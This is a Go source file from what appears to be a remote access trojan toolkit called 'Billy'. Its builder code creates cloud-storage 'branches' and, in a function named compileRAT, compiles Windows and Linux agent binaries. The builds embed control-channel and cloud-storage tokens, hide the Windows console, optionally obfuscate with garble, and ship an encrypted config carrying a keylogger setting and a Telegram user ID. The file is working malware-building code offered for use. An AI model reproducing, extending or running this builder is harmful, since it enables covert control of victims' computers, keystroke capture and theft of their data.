package builder

import (
	"Billy/domain/constants"
	"Billy/domain/controlChannel"
	"Billy/domain/encryption"
	"Billy/domain/errs"
	"Billy/domain/settings"
	"Billy/domain/storage"
	"Billy/internal/branch"
	"Billy/internal/cli"
	"context"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"time"
)

func GetBranches(storage storage.CloudStorage, branchManager *branch.Manager) ([]*branch.Branch, error) {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return nil, err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return nil, err
	}

	if err := InitStorageStructure(storage); err != nil {
		return nil, err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return nil, err
	}

	return branches, nil
}

func AddBranch(storageInfo *storage.StorageInfo, storage storage.CloudStorage, branchManager *branch.Manager, branchName string, controlChannelInfo controlChannel.ControlChannelInfo, controlChannelToken, telegramID string, proxyURL string, obfuscateBin, debugBin bool) error {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := InitStorageStructure(storage); err != nil {
		return err
	}

	randomPath := filepath.Join(constants.BranchesDir, generateRandomPath(32))

	branch := &branch.Branch{
		Name:    branchName,
		Path:    randomPath,
		Comment: "",
		Created: time.Now(),
	}

	encryptionKeys := encryption.NewEncryptionKeys()

	tmpDir, err := os.MkdirTemp("", "billy_branch_*")
	if err != nil {
		return err
	}
	defer os.RemoveAll(tmpDir)

	if err := branchManager.Create(branch); err != nil {
		return err
	}

	if err := createLocalBranchStructure(tmpDir, telegramID, *encryptionKeys, proxyURL); err != nil {
		return err
	}

	if err := compileRAT(tmpDir, controlChannelInfo.Name, controlChannelToken, branch.Path, *encryptionKeys, storageInfo.Name, storage.GetToken(), obfuscateBin, debugBin); err != nil {
		return err
	}

	cli.InfoPrefix("Uploading branch dir...")
	remotePath := branch.Path

	ctx := context.Background()
	if err := storage.UploadDir(ctx, tmpDir, remotePath); err != nil {
		return err
	}

	return save(storage, branch, tmpDir)
}

func createLocalBranchStructure(tmpDir string, userID string, encryptionKeys encryption.EncryptionKeys, proxyURL string) error {
	os.MkdirAll(filepath.Join(tmpDir, constants.BinDir), 0755)
	os.MkdirAll(filepath.Join(tmpDir, constants.LogsDir), 0755)

	permissions := settings.Permissions{
		Allowed:   []string{"ALL"},
		Forbidden: []string{},
	}
	userSettings := settings.UserSettings{
		Permissions: permissions,
	}
	generalSettings := settings.GeneralSettings{
		Language:   "en",
		Keylogger:  0,
		MainUserID: userID,
		ProxyURL:   proxyURL,
	}

	branchConfig := settings.SettingsRoot{
		General: generalSettings,
		Users:   make(map[string]settings.UserSettings),
	}
	branchConfig.Users[userID] = userSettings

	encryptedConfig, err := encryptConfig(branchConfig, encryptionKeys.SettingsKey, encryptionKeys.Salt)
	if err != nil {
		return err
	}

	if err := os.WriteFile(filepath.Join(tmpDir, constants.BranchConfigFile), []byte(encryptedConfig), 0644); err != nil {
		return err
	}

	return nil
}

func encryptConfig(config settings.SettingsRoot, key string, salt string) (string, error) {
	data, err := json.Marshal(config)
	if err != nil {
		return "", err
	}
	encrypted, err := encryption.Encrypt(string(data), key, salt)
	if err != nil {
		return "", err
	}
	return encrypted, nil
}

func generateRandomPath(length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, length)
	rand.Read(b)
	for i := range b {
		b[i] = chars[int(b[i])%len(chars)]
	}
	return string(b)
}

func compileRAT(tmpDir string, controlChannelName, controlChannelToken, branchPath string, encryptionKeys encryption.EncryptionKeys, cloudStorageName string, cloudStorageToken string, obfuscation, debugBuild bool) error {
	pkgPath := constants.AgentInjectedPath
	outputPathLinux := filepath.Join(tmpDir, constants.BinDir, constants.AgentFileNameLinux)
	outputPathWindows := filepath.Join(tmpDir, constants.BinDir, constants.AgentFileNameWindows)

	encryptionKeysJson, err := encryptionKeys.GetWithJson()
	if err != nil {
		return err
	}

	ldflags_windows := fmt.Sprintf("-s -w -H=windowsgui -X '%[1]s.RawControlChannelName=%[2]s' "+
		"-X '%[1]s.RawControlChannelToken=%[3]s' "+
		"-X '%[1]s.RawBranchPath=%[4]s' "+
		"-X '%[1]s.RawEncryptionKeys=%[5]s' "+
		"-X '%[1]s.RawCloudStorageName=%[6]s' "+
		"-X '%[1]s.RawCloudStorageToken=%[7]s' ",
		pkgPath, controlChannelName, controlChannelToken, branchPath, string(encryptionKeysJson), cloudStorageName, cloudStorageToken)

	ldflags_linux := fmt.Sprintf("-s -w -X '%[1]s.RawControlChannelName=%[2]s' "+
		"-X '%[1]s.RawControlChannelToken=%[3]s' "+
		"-X '%[1]s.RawBranchPath=%[4]s' "+
		"-X '%[1]s.RawEncryptionKeys=%[5]s' "+
		"-X '%[1]s.RawCloudStorageName=%[6]s' "+
		"-X '%[1]s.RawCloudStorageToken=%[7]s' ",
		pkgPath, controlChannelName, controlChannelToken, branchPath, string(encryptionKeysJson), cloudStorageName, cloudStorageToken)

	var tags []string
	if debugBuild {
		tags = []string{"-tags", "debug"}
	}

	windowsArgs := append(append([]string{"build"}, tags...), "-ldflags", ldflags_windows, "-o", outputPathWindows, constants.AgentMainFile)
	linuxArgs := append(append([]string{"build"}, tags...), "-ldflags", ldflags_linux, "-o", outputPathLinux, constants.AgentMainFile)

	var cmdWindows, cmdLinux *exec.Cmd

	if obfuscation {
		cmdWindows = exec.Command("garble", append([]string{"-tiny", "-literals"}, windowsArgs...)...)
		cmdLinux = exec.Command("garble", append([]string{"-tiny", "-literals"}, linuxArgs...)...)
	} else {
		cmdWindows = exec.Command("go", windowsArgs...)
		cmdLinux = exec.Command("go", linuxArgs...)
	}

	cmdWindows.Env = append(os.Environ(),
		"GOOS=windows",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)
	cmdLinux.Env = append(os.Environ(),
		"GOOS=linux",
		"GOARCH=amd64",
		"CGO_ENABLED=0",
	)

	mode := ""
	if obfuscation {
		mode += " (obfuscated)"
	}
	if debugBuild {
		mode += " (debug)"
	}

	cli.InfoPrefix("Compiling Billy for linux" + mode + "...")
	if out, err := cmdLinux.CombinedOutput(); err != nil {
		return fmt.Errorf("linux build failed: %v\nCompiler output:\n%s", err, string(out))
	}

	cli.InfoPrefix("Compiling Billy for windows" + mode + "...")
	if out, err := cmdWindows.CombinedOutput(); err != nil {
		return fmt.Errorf("windows build failed: %v\nCompiler output:\n%s", err, string(out))
	}

	return nil
}

func copyPath(dst string, src string) error {
	if _, err := os.Stat(dst); err == nil {
		if err := os.Remove(dst); err != nil {
			return err
		}
	}

	srcFile, err := os.Open(src)
	if err != nil {
		return err
	}
	defer srcFile.Close()

	dstFile, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer dstFile.Close()

	_, err = io.Copy(dstFile, srcFile)
	return err
}

func DeleteBranch(storage storage.CloudStorage, branchManager *branch.Manager, branchName string) error {
	if err := cleanBrokenBranches(storage, branchManager); err != nil {
		return err
	}

	if err := storage.CheckTokenValid(); err != nil {
		return err
	}

	if err := InitStorageStructure(storage); err != nil {
		return err
	}

	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	var branch *branch.Branch
	for _, b := range branches {
		if b.Name == branchName {
			branch = b
		}
	}

	if branch == nil {
		return errs.ErrStorageInvalidBranchName
	}

	if err := branchManager.Delete(branch.Name); err != nil {
		return err
	}

	if err := storage.Delete(branch.Path, true); err != nil {
		return err
	}

	return deleteSavedBranch(branch)

}

func cleanBrokenBranches(storage storage.CloudStorage, branchManager *branch.Manager) error {
	branches, err := branchManager.GetBranches()
	if err != nil {
		return err
	}

	branches_dirs, err := storage.ListDir(constants.BranchesDir)
	if err != nil {
		return err
	}

	branches_to_clean := []string{}
	for _, b := range branches_dirs {
		exists := false
		for _, exists_branch := range branches {
			if b == filepath.Base(exists_branch.Path) {
				exists = true
			}
		}
		if !exists {
			branches_to_clean = append(branches_to_clean, b)
		}
	}

	for _, b := range branches_to_clean {
		storage.Delete(filepath.Join(constants.BranchesDir, b), true)
	}

	return nil
}
